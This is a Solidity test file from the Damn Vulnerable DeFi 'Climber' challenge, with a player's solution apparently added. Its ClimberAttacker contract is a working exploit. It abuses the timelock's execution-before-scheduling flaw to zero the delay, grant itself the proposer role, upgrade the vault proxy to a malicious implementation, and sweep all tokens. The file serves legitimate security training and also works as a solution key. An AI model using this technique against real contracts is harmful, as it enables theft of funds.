// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {ClimberVault} from "../../src/climber/ClimberVault.sol";
import {ClimberTimelock, CallerNotTimelock, PROPOSER_ROLE, ADMIN_ROLE} from "../../src/climber/ClimberTimelock.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeTransferLib} from "solady/utils/SafeTransferLib.sol";

import {AccessControl} from "@openzeppelin/contracts/access/AccessControl.sol";
import {OwnableUpgradeable} from "@openzeppelin/contracts-upgradeable/access/OwnableUpgradeable.sol";
import {UUPSUpgradeable} from "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";
import {ERC1967Utils} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Utils.sol";

contract ClimberChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address proposer = makeAddr("proposer");
    address sweeper = makeAddr("sweeper");
    address recovery = makeAddr("recovery");

    uint256 constant VAULT_TOKEN_BALANCE = 10_000_000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 0.1 ether;
    uint256 constant TIMELOCK_DELAY = 60 * 60;

    ClimberVault vault;
    ClimberTimelock timelock;
    DamnValuableToken token;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deploy the vault behind a proxy,
        // passing the necessary addresses for the `ClimberVault::initialize(address,address,address)` function
        vault = ClimberVault(
            address(
                new ERC1967Proxy(
                    address(new ClimberVault()), // implementation
                    abi.encodeCall(ClimberVault.initialize, (deployer, proposer, sweeper)) // initialization data
                )
            )
        );

        // Get a reference to the timelock deployed during creation of the vault
        timelock = ClimberTimelock(payable(vault.owner()));

        // Deploy token and transfer initial token balance to the vault
        token = new DamnValuableToken();
        token.transfer(address(vault), VAULT_TOKEN_BALANCE);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(vault.getSweeper(), sweeper);
        assertGt(vault.getLastWithdrawalTimestamp(), 0);
        assertNotEq(vault.owner(), address(0));
        assertNotEq(vault.owner(), deployer);

        // Ensure timelock delay is correct and cannot be changed
        assertEq(timelock.delay(), TIMELOCK_DELAY);
        vm.expectRevert(CallerNotTimelock.selector);
        timelock.updateDelay(uint64(TIMELOCK_DELAY + 1));

        // Ensure timelock roles are correctly initialized
        assertTrue(timelock.hasRole(PROPOSER_ROLE, proposer));
        assertTrue(timelock.hasRole(ADMIN_ROLE, deployer));
        assertTrue(timelock.hasRole(ADMIN_ROLE, address(timelock)));

        assertEq(token.balanceOf(address(vault)), VAULT_TOKEN_BALANCE);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_climber() public checkSolvedByPlayer {
        //Attack Steps

        //1. call Timelock to `grantRole` to attack contract for PROPOSER_ROLE
        //2. call Timelock to `updateDelay` to 0
        //3. `schedule` the operations as PROPOSER_ROLE, target has to be a contract 
        //4. call Vault to `upgradeTo` the malicious implementation contract
        //5. call vault to call maliciouns sweepFunds to transfer all tokens to recovery address

        // delpoy a malicious contract ClimberAttacker
        ClimberAttacker attacker = new ClimberAttacker(recovery, vault, timelock, token);
        attacker.run();

      

    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertEq(token.balanceOf(address(vault)), 0, "Vault still has tokens");
        assertEq(token.balanceOf(recovery), VAULT_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }
}



contract ClimberAttacker{
        ClimberVault vault;
        ClimberTimelock timelock;
        DamnValuableToken dvt;
        address recovery;

    constructor(address _recovery, ClimberVault _vault, ClimberTimelock _timelock, DamnValuableToken _dvt){
            recovery = _recovery;
            vault = _vault;
            timelock = _timelock;
            dvt = _dvt;
        }

    address[] public targets = new address[](5);
    uint256[] public values = new uint256[](5);
    bytes[] public dataElements = new bytes[](5);
    
    function run() external {
          //Attack Steps
        //1. call Timelock to `updateDelay` to 0
        //2. call Timelock to `grantRole` to attack contract for PROPOSER_ROLE        
        //3.  `schedule` the operations as PROPOSER_ROLE, target has to be a contract, have to call the malicious contract to scheldue, and the arguments have to be the state varibale so can get the full dataElements[]
        //4. call Vault to `upgradeTo` the malicious implementation contract
        //5. call vault to call maliciouns sweepFunds to transfer all tokens to recovery address

          // set the targets[]
        
        targets[0] = address(timelock);
        targets[1] = address(timelock);
        targets[2] = address(this);
        targets[3] = address(vault);
        targets[4] = address(vault);
        

        // set the values[]
        
        values[0] = 0;
        values[1] = 0;
        values[2] = 0;
        values[3] = 0;
        values[4] = 0;
        

        // set the dataElements[]
        
        //1. timelock call updateDelay to 0
        dataElements[0] = abi.encodeWithSelector(
            timelock.updateDelay.selector,
            uint64(0)
        );
        //2. timelock call grantRole to give attack contract PROPOSER_ROLE
        dataElements[1] = abi.encodeWithSelector(
            AccessControl.grantRole.selector,
            PROPOSER_ROLE,
            address(this)
        );
   
        //3. attack contract call schedule operation
        dataElements[2] = abi.encodeWithSelector(
            this.scheduleSelf.selector,
            targets,
            values,
            dataElements,
            bytes32(0)
        );

        //4. upgradeTo the malicious implementation contract
        dataElements[3] = abi.encodeWithSelector(
            UUPSUpgradeable.upgradeToAndCall.selector,
            address(this),
            ""
        );
        //5. call sweepFunds to transfer all tokens to recovery address
        dataElements[4] = abi.encodeWithSelector(
            this.sweepFunds.selector,
            address(dvt),
            recovery
        );
        
  
        //execute all operations
        timelock.execute(targets, values, dataElements, bytes32(0));
    }

    function scheduleSelf(
    ) public {
        // have to use state Variable
        timelock.schedule(targets, values, dataElements, bytes32(0));
    }

    // proxy call this function donot have the state variable in the malicious contract
    function sweepFunds(address token,address _recovery) public{
        // need to tranfer the receiver address as argument becuase the proxy donot have recovery address in his code
        // because the proxy will call, so the balance of the token is in the proxy address
        IERC20(token).transfer(_recovery, IERC20(token).balanceOf(address(this)) );
    }
    // need to implement IERC1822Proxiable to be upgrade to new contract
    function proxiableUUID() public view returns(bytes32 slot){
        return ERC1967Utils.IMPLEMENTATION_SLOT;
    }
}
